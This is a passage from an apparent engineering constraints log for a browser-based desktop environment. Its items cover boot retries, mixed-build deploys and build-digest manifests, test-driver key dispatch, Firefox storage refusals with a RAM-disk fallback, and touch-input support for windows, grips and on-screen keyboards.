    `mountProvider` had no retry: a single `readRange` throw became a `FsError` and the mount was
    refused, which leaves `/usr` unmounted, so `seed.mjs` copies nothing, `files --desktop` exits
    and the reader sees a desktop with no icons. Constraint 350's concurrency fix removed the
    LATENCY cause of the same symptom and left this one, which is why the boot got faster and still
    failed.
    Measured 2026-12-11 against `https://nickchafy.com/`, cold headless Chrome: a failing boot
    carried `{"exit":1,"errno":29,"rows":0}` — EIO, from the program's own account — with
    `seed: null`, `providers: null` and ONE 404 in the page log. The shape is not a margin overrun:
    ~16 s against a 2.2 s healthy boot, which is 10,000 ms of waiting plus the `resultOf` budget,
    not a slow read. **That captured boot is the evidence for the defect**, and it does not depend
    on any rate.
    **The rate is not steady, and the first reading of it was wrong.** 4 of the first 22 boots
    failed, which priced the defect at ~18% and was written up as "roughly one boot in seven". A
    further **30 boots — 10 then 20 — were clean on the same unretried deployment**, so the honest
    figure is 4 in 52, with every failure inside the ~30 minutes after a deploy and none after.
    Cloudflare filling a cold edge cache from origin is the obvious reading and is NOT established
    here: what is established is that the failures CLUSTER, so a steady per-boot rate may not be
    quoted. **The lesson is the one 350 already paid for once**: the first measurement of a flaky
    dependency is an upper bound taken at its worst moment, and extrapolating a per-request rate
    through it over-claims.
    **The origin's own failure is real and was measured separately from the boot.**
    `bench/m3-provider/origin-blips.py` requests every manifest row six at a time: 372 requests gave
    one transport failure with no status to read (212's shape, not a 404 with a code); a 496-request
    run and a 62-request run gave none. 1 in 930 is the pooled figure and it carries the same
    clustering caveat. **A browser User-Agent is load-bearing in that rig** — Cloudflare's bot rules
    answer `Python-urllib` with 403 on `src/bin/*.mjs`, so a rig without one measures the bot rule
    and reports it as the product (350 records that confound).
    **The fix is justified by the failure mode and not by the rate**, which is why the correction
    above changes nothing about it: a filesystem that refuses on any one of 62 reads has no margin
    at any rate above zero, and the retry costs a clean mount nothing (`report.retries` is 0).
    **The 62 is the figure at measurement time and the count only grows.** On 2026-12-12 a boot
    read **76** provider objects — 70 `/usr`, 2 `/etc`, 4 `/bench` — measured two ways that agree:
    `scripts/publish.py` derives 76 rows from `src/kernel/providerfs.mjs`, and the manifest work's
    wire instrumentation counted the same split per mount. The direction is what matters to the
    argument above, not the number: every object added to a manifest removes margin, so the
    no-margin claim gets stronger with the tree and never weaker. A per-boot rate still may not be
    quoted from it. **And the count must be asked of a tool rather than grepped** — a hand-written
    regex over `providerfs.mjs`'s `path:` rows answered 86 here, over-counting by 10 against both
    real derivations, which is the arithmetic `docs/PRACTICES.md` P9 is about.
    **The fix is a bounded retry that masks nothing.** `READ_ATTEMPTS` is 3 and
    `RETRY_BASE_MS` 50, doubling, because a refused connection needs its backlog to drain (212) and
    zero would retry into the same refusal. A row the provider genuinely lacks is refused on the
    FIRST ask and names its own path, so nothing is masked and nothing is delayed either.
    **The probe and the reads MUST agree about which failures are transient, and the first version
    of this fix did not.** It retried the probe on `PROBE.UNREACHABLE` alone while a read retried
    EVERY throw. `PROBE.STATUS` covers a 503 and a 404 both, and the probe reads `entries[0]` — so
    object 0 was the one row whose transient 503 refused the whole mount, while the same 503 on any
    other row survived three attempts. That is the defect the retry was added to prevent, reachable
    through the retry itself. Caught by a critic, not by a clause; `bench/m3-provider/probe.mjs`
    asserted the wrong behaviour (`statusProbes == 1` for a 404) and was green over it.
    The rule is now `TRANSIENT_STATUS` — 408, 429, 500, 502, 503, 504 — read by TWO predicates
    because the probe RETURNS a verdict and a read THROWS. **A bare status cannot carry it**: every
    verdict that names no status (`REDIRECTED`, `OVERSIZE`, `SHORT`) would read as retryable, and
    those are configuration facts that must refuse on the first ask (347). A TRANSPORT failure is
    recognised by NOT being an `FsError` at all, which is the shape `fetch` actually produces (212).
    **The count is published because a retry nothing can observe is a retry no check can assert.**
    `report.retries` is the one reading, and `a clean mount retries nothing` is the clause that stops
    it being a counter that is always non-zero.
    **Four controls, each moving a different subset**, over `bench/m3-provider/probe.mjs`'s 110
    clauses: `READ_ATTEMPTS = 1` reddens the eight retry clauses; retrying the probe on ANY failure
    reddens exactly `and a 404 probe is NOT retried`; making `readRetrying` return empty bytes
    instead of throwing reddens the four clauses about a refusal being reported, two of which
    predate this change; and **restoring the asymmetry above reddens exactly three** — `a 503 on the
    probed row is retried, not fatal` plus the two that catch a read retrying a 404. The last is the
    one worth keeping: it is the only control whose world shipped, briefly, and passed.

358. **A deploy is not atomic across objects, so a boot that reads 62 of them can be served two
    builds at once — and no retry fixes that.**
    Measured 2026-12-11, cold headless Chrome against `https://nickchafy.com/` carrying 357's retry:
    one boot of 25 failed in 0.53 s with `/www/shell.mjs did not load … '/src/abi.mjs' does not
    provide an export named 'MONO_ADVANCE_PER_PX'`. Both files exist and agree in the repository, so
    the two objects came from two different builds in ONE page load.
    **This is what 357's clustering was, and 357 does not close it.** The same run still failed 4 of
    25 boots, three as `no process took WROLE_DESKTOP within 10000 ms`, against 4 of 52 before the
    retry. In both measurement rounds every failure fell inside the window just after a deploy and
    the 30 and 12 boots that followed were clean. **Asking twice during a mixed deploy returns the
    same mixed state**, which is why a bounded retry moved the rate not at all — the retry answers a
    transport failure, which was measured and is real, and not this.
    **A module graph is the worst shape for it.** `www/shell.mjs` and `src/abi.mjs` are one graph
    with a named-export contract, so a mismatched pair is a hard `SyntaxError` at link time rather
    than a stale byte — the page does not render at all. The failure is honest and loud, which is
    the only good thing about it.
    **What this constrains: a version stamp, not a retry.** The product has no way to tell that the
    objects it is reading belong to one build. `scripts/publish.py` writes the tree verbatim and
    nothing carries a build id, so neither the preflight nor `mountProvider` can refuse a mixed
    read. Until something does, a reader who loads during a deploy may get a page that cannot link
    its own modules, and the only mitigation available is a reload.
    **"Deploy-correlated" is as far as the evidence goes, and a later run narrowed it further.**
    25 boots started immediately AFTER a deploy was confirmed live — `curl` for a string only the new
    build carries — came back **25 of 25 clean, max 2.36 s**. So the window is not "after a deploy"
    but narrower than the time it takes to confirm one landed, and the two runs that failed had begun
    while propagation was still in flight. 37 consecutive clean boots now stand on the settled
    deployment.
    **What is not known**, labelled rather than guessed: whether the three `WROLE_DESKTOP` failures
    share the module mismatch's cause. The mismatch PROVES mixing happens; it does not prove mixing
    is what refused those mounts. A failing boot with `report.retries` read off it has not been
    captured, because no failure has recurred in 37 boots. Non-zero retries with EIO would mean the
    retry fired and was not enough; zero would mean the cause was never a transport failure.
    **A rate taken in the minutes after a deploy is an upper bound on the worst moment**, which is
    357's own lesson arriving a second time in the same subject.

359. **A build id is a label and a per-object digest is the check, and the module graph is outside
    both.**
    358 asks for a version stamp. One stamp alone cannot answer the question it is asked: a page
    holding "this is build X" learns nothing when the object it just read came from build Y and
    carries no claim at all. So `scripts/publish.py` writes `build.json` at the published root as
    `{"id": "<64-hex>", "files": {"<root-relative path>": "<64-hex sha256>"}}`, and the `files` map
    is the comparable part. `src/abi.mjs` holds the one definition — `BUILD_MANIFEST`, `DIGEST_HEX`,
    `buildKeyFor`, `parseBuildManifest` — because the kernel and the page are the two readers and
    `abi.mjs` is the only module both may import.
    **The id is derived in one language.** It is the sha256 of the sorted `path\ndigest\n` listing,
    computed in `scripts/publish.py` and never recomputed in JavaScript. A derivation written twice
    across a language boundary is two renderers of one fact; this one has a publisher and readers,
    so only the publisher derives.
    **A content id and not a git sha.** `publish.py` copies the working tree, so a git sha would
    name a commit the published bytes may not match. Identical input gives an identical id, which is
    what makes a redeploy of unchanged bytes a no-op to every reader.
    **An absent manifest leaves a boot unverified and MUST NOT refuse it.** `build.json` is
    generated and is not in the repository, so `scripts/serve.py` has none. `parseBuildManifest`
    answers `null` rather than throwing for exactly this: a gate that refuses the development server
    is a gate nobody runs.
    **What this does not cover, and it is the failure 358 actually measured.** The module graph is
    linked by the BROWSER. `www/shell.mjs`'s `import` of `/src/abi.mjs` is not a fetch this code
    makes, so no digest can be interposed on it, and the `MONO_ADVANCE_PER_PX` link error remains
    undetectable in advance. The manifest covers what the kernel fetches — the provider mount's 62
    objects — and for the module graph the only honest move is to say, when a module fails to link,
    that a deployment mid-update is a likely cause and a reload is the fix. Detection, not
    prevention, and the distinction is the constraint.
    **A digest's test is the hex class and the length, and the length alone is a total outage.**
    `parseBuildManifest` first tested only `length === DIGEST_HEX`. Measured: 64 `z`s parsed, and so
    did correct digests spelled in UPPERCASE — both then disagreed with every row, refused every
    mount, and killed the desktop from a CORRECT origin. That is strictly worse than the
    intermittent mixed read this exists to catch, because it is total and it fires when nothing is
    wrong. Lowercase is what both producers already emit — `hexdigest()` in Python,
    `toString(16)` in `digestHex` — so the case was an undeclared contract held in two places and is
    now checked in one. `src/abi.mjs`'s `selfTest` refuses to load the module without it, which is
    the control: the length-only version names
    `{"id":"aaaa…","files":{"a":"zzzz…"}}` as accepted and the module does not load.
    **A stale manifest and one mixed object are different faults with opposite remedies**, so the
    read loop counts mismatches and finishes its sweep before it throws. Every row disagreeing means
    the manifest is from another build and a reload fetches the same one; a subset disagreeing means
    the deploy is in flight and a reload lands inside one build. Measured on the published tree as
    `1 of 70 | mixed-build` against `70 of 70 | every-row-disagreed`.
    **The page and the kernel read the manifest separately, and the disagreement is the detection.**
    Two reads of one `no-store` file in one load can land on two builds. Then every object agrees
    with the manifest beside it, every mount reports `verified`, and the page is running modules from
    somewhere else — 358 with the gate for 358 reporting success. Comparing the two ids is the only
    thing that sees that world, which is why a mount's failure report carries its `buildId` as a
    FIELD and not inside its message. `/build.json` is also the one file `_headers` sends `no-store`,
    for the same direction of reasoning: a cached manifest describing a redeployed tree mismatches
    everything and would refuse every mount.
    The 62-object figure above is 358's, measured when it was taken; the same boot read 76 provider
    rows on 2026-12-12 (70 `/usr`, 2 `/etc`, 4 `/bench`), and the manifest digests 127 published
    files. The count grows with the tree, which is the point — it is not a constant to assert
    against.

360. **A driver dispatches a key's `key` and its `code` as one string, so the one key where they
    differ reaches no process.**
    `scripts/cdp.py`'s `KEYS` is named by `code` and sent that one name as both fields. For every
    other row the two coincide — "Enter", "Tab", "ArrowLeft", "Home" — so the conflation never
    showed. Space is the one place they part: `code` is `Space`, `key` is a single space.
    `bytesForKey` (`src/wm/terminal.mjs`) encodes a key only when `key.length === 1`, and the
    keysym table has no `Space` row by design, so a press dispatched as `key: "Space"` yields no
    bytes, matches no keysym, and is dropped by `winhost`'s keydown handler before any process
    hears it. No error anywhere; the clause simply never fires.
    Measured 2026-12-12: `bench/m32-strace/drive.py --gestures` refused LOUDLY with
    `no virtual key code recorded for ' '`, which was the lucky half. The obvious repair — spelling
    the call `press("Space")` — is the silent one, and it is the repair a reader reaches for because
    the table is named that way.
    **The split is not symmetrical with the chord rule and MUST NOT be collapsed into it.** A chord
    binds on `code` because a chord is a physical gesture (313); a keysym and a byte come off `key`
    because they are characters (299). A driver owes BOTH fields their own value for exactly that
    reason: it is feeding two tables that disagree on purpose.
    **And the two drivers MUST take the same spelling.** `scripts/bidi.py`'s `press` already
    accepted a bare single character, so `" "` worked in Firefox while Chrome needed `"Space"` — one
    clause, two spellings, two different gestures, and a second-engine gate that passes while the
    Chrome one silently does nothing. That is the engine-disagreement class arriving through the
    DRIVER rather than through the engine, which is worse: the divergence is in the instrument.
    `KEY_FOR_CODE` holds the one override and `CODE_FOR_KEY` is DERIVED from it, so a second
    hand-kept map cannot drift from the first.

361. **A pushed text run is not a visible text run, so a layout pass over `Surface.runs` reports
    overlaps of pixels that were never on the canvas.** `Surface.runs` recorded `{x, y, size, text,
    flags}` and no clip, so it could not answer the only question a layout check asks. Measured
    2026-12-12 on the learn view: `'121'` x=[64,104], `'881'` x=[176,216] and `'strace.mjs(4)'`
    x=[236,382] were all reported overlapping `'/proc/4/fd  4 entries: 0 1 2 3'` x=[16,378]. All
    three are step rows inside the clip `src/bin/strace.mjs` sets at `[0, STEPS_TOP, listRight,
    maxRows * ROW_H]`, all three sit past its bottom edge, and none reached the canvas. The program
    draws `maxRows + 1` rows DELIBERATELY so the list is cut at its viewport instead of ending in a
    gap, which means the extra row is not a defect to be removed — the record was the defect. **The
    clip is recorded in the renderer and not re-derived in the check.** A pass that computed the
    clip from `STRACE_METRICS` would be a second renderer of one fact, and the first thing it would
    stop tracking is a program that changed its own viewport. **It is the applied clip and not the
    requested one**, which is the opposite of `Surface.clip`'s rule and deliberate for the same
    reason. `Surface.clip` answers what the program ASKED for and is set even when the `noClip`
    control stops the pixels following; the per-run field answers whether a reader could SEE it, so
    under `noClip` it stays null and the overlap a clip was hiding becomes real to whoever is
    reading. That is what keeps `noClip` a negative control for a clip-aware pass rather than a
    world the pass agrees with silently. **Intersected, never replaced**, because a canvas clip only
    ever narrows; a second clip stored as a replacement widens the region a run is credited with and
    hands back the false positives the field exists to remove. An EMPTY clip answers "invisible" and
    not "unclipped" — a run inside a collapsed viewport is the most invisible run there is. **And
    the pass refuses rather than reverting.** With the field absent every clipped run reads as
    unclipped and the pass returns to its three false positives, green or red for the wrong reason
    with nothing naming the cause, so `bench/m32-strace/drive.py` prints FATAL and names
    `src/wm/surface.mjs` instead.

362. **A driver's own tally counted only the clauses the page reported, so its sentence
    contradicted its exit code.**
    `bench/m32-strace/drive.py` took `good`/`bad` from `report(base, "proofs")` alone, while the
    LAYOUT and GESTURE clauses set the exit code directly. Measured 2026-12-12 against a real
    failing layout clause: the run printed `M32 drive: FAILED (54 pass, 0 fail)` — zero failures
    beside the word FAILED. A reader who trusts the figures over the word reads a clean run.
    The exit code was correct throughout, which is precisely why it survived: `scripts/check.py`
    reads the status and nothing automated reads the sentence. A tally MUST cover every clause its
    command ran, which is 77 here and was 54.

363. **A `SecurityError` from `createSyncAccessHandle` is a browser storage mode and not a missing
    capability, and the preflight MUST say which.** A reader reported the deployed origin refusing
    to boot in Firefox — in a private window AND in a normal one — with nine preflight rows present
    and exactly one missing: `OPFS sync handle MISSING SecurityError`.
    **The build was not the cause and was measured not to be, at the same hour.**
    `bench/shell-landing/firefox-preflight.py --url https://nickchafy.com/` scored 7 of 7 against
    that same deployment on a throwaway profile, so nothing about the page, the headers or the
    assembled site had to be investigated.
    **MEASURED, FIREFOX 156, `bench/shell-landing/firefox-storage-mode.py`**, four profiles against
    the deployment: a default profile gets the handle; `browser.privatebrowsing.autostart = true`
    refuses it with `SecurityError`; `network.cookie.cookieBehavior = 2` refuses it with
    `SecurityError`; `privacy.sanitize.sanitizeOnShutdown` + `clearOnShutdown_v2.cookiesAndStorage`
    does NOT — clearing at shutdown leaves the handle available during the session. Each refusing
    mode takes **exactly that one row** and leaves the other nine present, which is why the reader's
    report had nine.
    **`browser.privatebrowsing.autostart` is what makes "private and normal both fail" have an
    explanation.** It is what Firefox's "Never remember history" sets, and it puts EVERY window in
    private browsing — so a reader in that mode has no non-private window to compare against and
    reads the site as broken. Without naming it, the row's bare exception name sends them looking
    for a missing capability they have.
    **The refusal is correct as a reading and was wrong as a veto — corrected by constraint 364.**
    As first written this clause said the gate must not be softened, on the argument that a
    filesystem needs storage outliving the tab and that constraint 28's rule applies one layer
    down. That argument holds for a volume whose bytes are SUSPECT; it does not hold here, because
    the browser is not offering damaged storage, it is offering none, and the owner's call is that
    persistence is not a requirement of this product. Constraint 364 carries the device that makes
    the reading survive without the veto. What is unchanged: the row still measures, still prints,
    and is never reported as present when it was refused.
    **The diagnosis is branched on the exception name and not attached to every failure**, because
    `NoModificationAllowedError` (a lock another context holds) and a plain absence are different
    worlds, and a storage-settings paragraph printed under either would be the same mistake this
    constraint is about, inverted.

364. **A browser that refuses synchronous storage MUST still get a desktop, so the kernel carries a
    device of its own and the preflight row stops being a veto.** Constraint 363 measured the
    refusal and named it; this one says what the system does about it. The owner's instruction:
    *"ideally the website should not require to setup their browser in any special manner"*, and
    then *"persistence is not a requirement"*.
    **The device is `src/kernel/ramdisk.mjs`**, which answers the OPFS handle surface
    `iocore.mjs` actually uses — `getFileHandle`/`getDirectoryHandle`/`removeEntry`/`entries` on a
    directory, `createSyncAccessHandle`/`getFile` on a file, and
    `read`/`write`/`truncate`/`getSize`/`flush`/`close` on a handle — in memory. It is a DEVICE and
    not a filesystem: `src/fs/` is unchanged, the journal is appended for real, the superblock is
    written for real, and `scripts/fsfuzz.py`'s gate is untouched. Named for Linux's `brd` because
    `tmpfs` is already taken one layer up, at `/tmp`.
    **It MUST throw what OPFS throws, because `iocore.errnoOf` switches on `e.name`.** A device
    that threw a plain `Error` would turn every refusal into the default errno, so
    `NotFoundError`, `NoModificationAllowedError` and `InvalidModificationError` are raised by
    name, via `DOMException` where the engine has one. The per-name exclusive handle is the one
    behaviour a gentler double would have dropped, and constraint 47's arbitration is written
    against it — `bench/ramdisk/probe.mjs --control no-lock` is the world without it, and it moves
    exactly the clause that names it.
    **The capability is exercised and never inferred from the API's presence.**
    `createSyncAccessHandle` is a function in every engine this runs in and still answers
    `SecurityError` in the modes constraint 363 measured, so the kernel creates a probe file at the
    real root, takes a handle, closes it and removes it, once per boot, before the storage edge
    starts. The happy path pays one create plus one handle plus one remove — about 0.6 ms by
    constraints 22 and 24 — which is the price of not finding out by timing out.
    **`NoModificationAllowedError` counts as working.** It means another holder has the lock, so
    handles ARE being granted; reading it as a refusal would put a reader with two tabs open onto a
    ramdisk and silently lose the files in the volume they already had.
    **RAM mode forces the storage edge inline, and this is not the M0b control.** OPFS is per
    ORIGIN, which is the only reason the dispatch kernel and the I/O worker can share a volume at
    all; a ramdisk is per AGENT, so an edge in its own worker would hold a second, empty disk and
    the superblock this thread read would never be the one the journal was appended to.
    `src/kernel/io-inline.mjs` already implements the same `request()` surface, so the cost is the
    measured inline penalty (constraints 58, 59) and no second storage edge. The `bench=1` guard
    stays on `cfg.ioInline` alone: the control is still a control, and RAM mode is a product path
    that a page may not ask for. **THAT LAST CLAUSE IS SUPERSEDED BY 395** — a page may now ask for
    the device, and the `bench=1` guard still stays on `cfg.ioInline` alone, for a reason this
    sentence had conflated with it: `ioInline` selects a different EDGE over the same device, and
    only that can publish one device's latencies under another device's name.
    **THE PREFLIGHT ROW BECOMES OPTIONAL AND `required` BECOMES DATA.** `www/index.html` had the
    requirement as a test on the row's name (`name !== 'backdrop-filter'`); three of its ten rows
    are now optional for three unrelated reasons, so it is a fourth field on the row instead — a
    predicate spelling two reasons is where the third is forgotten.
    **Nothing about the fallback is rendered, by instruction**: *"dont mention it in ui"*. The row
    prints `absent` with the exception name and asks the reader for nothing, because asking them to
    change a setting that no longer changes the outcome is worse than silence. The fact is
    published as DATA for a gate instead — `report.storageRefused` on the page, and
    `fsState().store` / `storeWhy` from the kernel, which is what a check asserts against.
    **A RAM volume publishes an unknown capacity, and that is the honest figure.**
    `navigator.storage.estimate()` is about the ORIGIN's OPFS allowance, and `statfs` turns a
    quota into `blocks` and `bfree` — so handing it to a volume living in the tab's heap tells
    `df` the whole allowance is free, and a reader about to copy a file larger than the heap is
    told it fits. There is no number to substitute: a ramdisk's ceiling is however much the tab
    can allocate, which no API publishes. So `STORE.quota` is `null` under `ramMode` and `statfs`
    falls through to its own `{ usage: counted.bytes, quota: 0 }`, which `src/bin/df.mjs` already
    draws as `-` rather than 0% full. Found by a critic on the change that introduced it.
    **A harness that measures storage MUST gate on the device, and two do not yet.** `cfg.ioInline`
    refuses outright under `ramMode`, because M0b's control prices the inline edge against OPFS
    (constraints 58, 59) and on a ramdisk there is no OPFS to price — the run would publish RAM
    latencies under the other device's name with every expectation green, which is the stale-copy
    failure CLAUDE.md names as the worst outcome available. **The guard is narrower than the
    problem and the remainder is recorded rather than implied**: `bench/m19a-seed/probe.py` prices
    the seed per phase and `check_m2` writes 10,000 files, neither reads `fsState().store`, and on
    a browser that refuses the handle both would be about the ramdisk without saying so. They are
    not gated here because this is the kernel and not their rig; `store` is published so each can.

365. **`touch-action: none` ON A window frame is the difference between A window that drags and one
    That does NOT, and nothing in the gesture's own code was wrong.** Measured on the bare URL at
    390x844 / dpr 3 with touch emulation (`bench/m35-touch/probe.py`, Chrome 158): a caption swipe
    of 150 px delivered `pointerdown`, **ONE** `pointermove`, then **`pointercancel`** — the browser
    claimed the gesture for panning and took it away — and the window moved **2 px**. With
    `touch-action: none` on `.aero-desktop .window` the same swipe delivers nine `pointermove`s, no
    cancel, and the window moves the full **150 px**; `WinHost.stats.pointers` reads 13 against 3.
    `src/wm/window.mjs` needed NO change: `#startDrag` and the eight grips were already
    `pointerdown` gestures a finger satisfies. **The property goes on the frame and NOT on the
    DESKTOP**, and that is not a style choice: the value is intersected over the whole ancestor
    chain up to the element implementing the gesture
    (<https://www.w3.org/TR/pointerevents/#the-touch-action-css-property>), so `none` one level
    higher is FINAL and no descendant can put panning back — which would take the taskbar band's own
    swipe away, and the band is a real `overflow-x: auto` scroller (M22). `.taskbar-band` therefore
    carries `touch-action: pan-x`. **`none` and NOT `manipulation`**: `manipulation` keeps panning
    and drops only the double-tap zoom, and panning is exactly what cancels the drag.

366. **The eight resize grips are 4 TO 10 CSS px AND A finger cannot hit any of them.** Measured at
    390x844 (`bench/m35-touch/probe.py`): `n` 4 px tall, `s`/`w`/`e` 6 px, the four corners 10x10.
    The thickness is `WIN_INSET`, deliberately — a grip wider than the border swallows clicks meant
    for the client area (`src/wm/window.mjs`) — so the fix is a hit box under a coarse pointer and
    never a wider border. **Two cited floors, NOT one and its half**: the corners get WCAG 2.2 SC
    2.5.5 Target Size (Enhanced)'s 44 CSS px because a corner resizes both axes and is the target a
    hand aims for, and the edges get SC 2.5.8 (Minimum)'s 24 px, because the enhanced figure on two
    opposing edges eats 88 px of a 390 px window's client area and a tap meant for a program would
    resize the window instead. `!important` is required and is why it is a separate rule:
    `src/wm/window.mjs` writes the extent INLINE so a host without the skin is still resizable, and
    an inline declaration outranks any selector. **A phone never reaches this rule** — 372's screen
    test maps a normal window maximized and `.is-maximized .window-grip` is `display: none` — so the
    device it is for is the TABLET, which is the one with both a finger and a floating frame, and
    `bench/m35-touch/probe.py` has a second viewport for exactly that reason.

367. **A long press raises no context menu, AND A finger drag delivers no press at all.** Two
    measurements, one cause: the browser's compatibility mouse events. A 1.2 s hold on the desktop
    at 390x844 left `WinHost.stats.contextmenus` at **0** — no engine synthesises `contextmenu` from
    a hold over non-selectable content — so every verb behind a right-click (New folder, Delete,
    Rename, the window menu, the jump lists) was unreachable. And **during a committed touch drag
    `mousedown` never fires**: the sequence is `pointerdown`/`pointermove`×n/`pointerup` and the
    compat `mousedown`/`mouseup`/`click` arrive only for a TAP. `send(WPTR_DOWN | clickBits(e), e)`
    is wired to `mousedown` — rightly, because `pointerdown.detail` is 0 in both engines
    (constraint 300) — so a program received a stream of `WPTR_MOVE` records with a button held and
    **no DOWN in front of them**: a drag it never saw begin. `src/wm/touch.mjs` translates both: a
    hold that never moved becomes a right-button `pointerdown`+`mousedown`+`mouseup`+`pointerup` at
    the landing point, and a hold that then moves becomes a left-button `mousedown` at the landing
    point followed by the browser's own moves. **The events are dispatched and the records are NOT
    Built by hand**, so the record a process receives comes off the same line of code a mouse's does
    and "the same behaviour as the desktop" is structural rather than promised. The price is
    `isTrusted: false`, which is COUNTED and not hidden — `stats.touchPresses`, `touchMenus`,
    `touchWheels`, `touchSuppressed` — because `#keys`'s own `retired.trusted`/`synthetic` split
    already establishes that a page able to satisfy a "real input" clause by talking to itself is a
    harness defect. A clause about a MOUSE must read `rightPresses` minus `touchMenus`.

368. **A synthesised press MUST carry `detail: 1`, AND A double tap's count MUST stay the
    BROWSER's.** `clickBits` reads `event.detail` (constraint 300), so a synthesised press with no
    `detail` contributes no count and one with `detail: 2` arrives as a double-click nobody made.
    `src/wm/winhost.mjs`'s `#wireTouch` therefore sets 1 and emits NOTHING for a tap: a tap's
    `mousedown` is the browser's own and already carries 1 then 2 across a double tap, measured
    (`bench/m35-touch/probe.py`'s "a double tap still opens a window" is green with no synthesised
    press involved). **The split is what makes both work**: `TouchTrack.end`'s `tapIsOurs` is false
    for a tap and true for every committed gesture, and a committed drag delivers no compat mouse
    events at all — so the two paths cannot both fire for one finger.

369. **A window placed at userland's origin hangs off A PHONE, and the clamp is right to let it.**
    Measured on the bare URL at 390x844: the terminal booted at `x 176, w 390` — **176 px of it
    reachable** — with four of its eight grips off-screen entirely. `clampBox` bounds the LEFT edge
    at `surface.w - MIN_VISIBLE`, which keeps 72 px of caption grabbable and is correct desktop
    behaviour (Windows 7 lets a window be dragged off the right edge). The defect is the PLACEMENT:
    `WIN_ORIGIN_X` is 160 and a default frame is 560 wide, which is a desktop's arithmetic. **THE
    Answer is the phone shell's and NOT A new clamp**: Phosh — GNOME's phone shell, the one running
    on hardware — maximizes every toplevel and makes the window list the way between them, because a
    floating frame on a 390 px viewport is a frame with half of it off the screen. The host ASKS
    (`askState` → `win-show-ask` → the kernel → `win-show` → `Win.setState`) and does not act, which
    is constraint 226's rule and the reason `onState` exists: the kernel stays the only authority on
    a show state.

370. **No element on the live desktop is an editing host, so no on-Screen keyboard can ever
    APPEAR.** Measured at 390x844: the document contains **ZERO** `input` elements, **ZERO**
    `textarea`s and nothing with `contenteditable`; `document.activeElement` is `PRE.terminal`,
    which
    is `tabIndex = 0` and `role = "textbox"` and is NOT editable, and a surfaced window's focus
    target is a `canvas`, which is not either. A mobile keyboard is a property of an editing host
    and
    not of focus, so the terminal, the shell and every program that reads a key were unreachable by
    hand — not awkward, unreachable. `src/wm/winhost.mjs`'s `#softKeys` adds one 1x1 transparent
    `textarea` per window whose `value` is cleared on every event and which is never read as text;
    every byte leaves through `#keys`, the same function the physical keyboard already calls. **TWO
    Listeners and they are NOT redundant**: `keydown` carries Enter, Backspace, the arrows and every
    chord, but a software keyboard commonly reports `key: "Unidentified"` or fires no `keydown` at
    all for an ordinary character — the character is in `beforeinput`'s `data` and nowhere else, and
    a software Return arrives as `inputType: "insertLineBreak"` with **no `data`**, which a handler
    reading `data` alone drops and which is the one key that submits a command line. **And the
    BROWSER's default focus has to be refused**: a `pre` and a `canvas` are both focusable, so
    pressing one focuses it by default action after `pointerdown` has already moved focus to the
    helper — the reading was `activeElement: PRE.terminal` on a device where the helper had held it
    a
    moment earlier, and the window still could not be typed into. The `preventDefault` is on
    `mousedown`, after the `WPTR_DOWN` record is already out, and it is CONDITIONAL on the helper
    being the target so a mouse-and-keyboard host's focus path is byte for byte what it was.

371. **A target floor derived by halving another one is NOT A FLOOR.** `TARGET_MIN_AA_PX` was
    written as `TARGET_MIN_PX / 2`, which computes **22** CSS px, under WCAG 2.5.8's **24** — with a
    comment beside it claiming it cleared that figure. The false claim and the number that falsified
    it were three lines apart. `bench/m35-touch/probe.py` caught it because its clause asserts the
    RENDERED figure against 24 and not against whatever the stylesheet computed, which is the
    general
    rule: a gate that reads its expectation out of the thing under test cannot fail. Both floors are
    now separately cited constants with no arithmetic between them.

372. **A mobile layout rule MUST ask about the screen and never about one window's REQUEST.** The
    phone fill test was first written as "does the box this window asked for fit the work area",
    which is the obvious shape and is wrong in a way no phone can show. `scripts/check.py --only
    m16` found it: M16 drives a REAL resize grip at four frame sizes on a 1280x820 desktop and one
    of those sizes is deliberately BIGGER than the desktop, so that window was mapped maximized,
    `.is-maximized .window-grip` took its grips to `display: none`, and all four driven resizes came
    back identical — `{x: 0, y: 0, w: 1264, h: 560}` four times, 46 expectations and the whole of
    M16's subject taken out by a mobile rule. **A desktop reader who opens A window bigger than the
    Screen gets it clamped**, which is what `clampBox` has always done and is the right answer;
    maximizing is for the reader with no room for a floating window at all, and that is a property
    of
    the device. `screenMustFill(workArea, DEFAULT_W, DEFAULT_H, MIN_VISIBLE)` is the corrected form
    —
    "the work area cannot hold a default window plus the margin that makes it reachable" — spelled
    in
    the constants that already decide both, answering at 632 x 432 CSS px on this skin. **Both axes,
    And the second is NOT symmetry**: a landscape phone is about 844 x 350 CSS px, which passes any
    width threshold ever written and still cannot show a 360 px window below a 48 px origin. The
    superseded implementation is kept as `bench/m35-touch/probe.mjs`'s `fill-by-window-size` control
    — the code that was really here and really wrong, which is a better control than an invented
    mutation (`bench/m21-bin/sidecar.mjs` is the precedent). **It moves exactly one clause**, and
    that precision IS the finding: the two tests agree about every DEFAULT window on every device,
    so
    the only world where they differ is a window bigger than its screen, which is why the defect was
    invisible until a check drove an oversized frame.

373. **A touch translation wired on A WINDOW's body reaches nothing else, and the shell's chrome is
    NOT A window body.** `WinHost.#wireTouch` is wired on `win.bodyEl` because that element outlives
    every content mode, which is correct for the four gestures a window's CONTENTS owe a finger —
    and
    it is also the whole of why two gestures were silently unreachable. **The caption is a SIBLING
    of
    the body, not a descendant**, so a hold on a title bar reached no listener at all: a finger
    produces `button: 0`, `src/wm/window.mjs`'s caption handler sends anything that is not
    `button === 2` to `#startDrag`, and a hold that never moves drags nowhere and then ends. The
    window menu was the one gesture in this shell a touchscreen could not make. The taskbar's jump
    list is the same shape one level further out: a taskbar button is page-side chrome and not a
    window at all. **Both are fixed by dispatching A right press on the element itself**, through
    `wireLongPress` in `src/wm/touch.mjs`, so `Win`'s own `button === 2` branch and `Taskbar`'s own
    `pointerdown` branch are what run — one definition of each menu, and the relationship a
    `keydown` listener already has to the same handler. **`pointerdown` AND `pointerup` ONLY, NO
    `mousedown`**: both readers key on `pointerdown` and each file's own comment records that a real
    right press delivers BOTH events for one gesture, so sending the pair would open the menu twice
    (279). **The decision is shared and the wiring is NOT**, which is the division that matters:
    `TouchTrack` says what a hold is, so the caption, the taskbar and a window body cannot disagree
    about 500 ms or 8 px, while a body dispatches at a viewport point through `elementFromPoint`
    (its listener is the canvas inside it) and chrome dispatches on itself. Folding the two wirings
    together would need a parameter that tells the cases apart, which is the signal to split. **THE
    CAPTION's drag is already in flight when the press fires and that is safe**: `pointerup`
    precedes `touchend`, so the drag has ended, and a hold inside the slop armed no snap.
    `bench/m35-touch/probe.py --control no-chrome-hold` is the world it was found in, and it moves
    exactly the three chrome clauses — every clause about a window BODY stays green, which is the
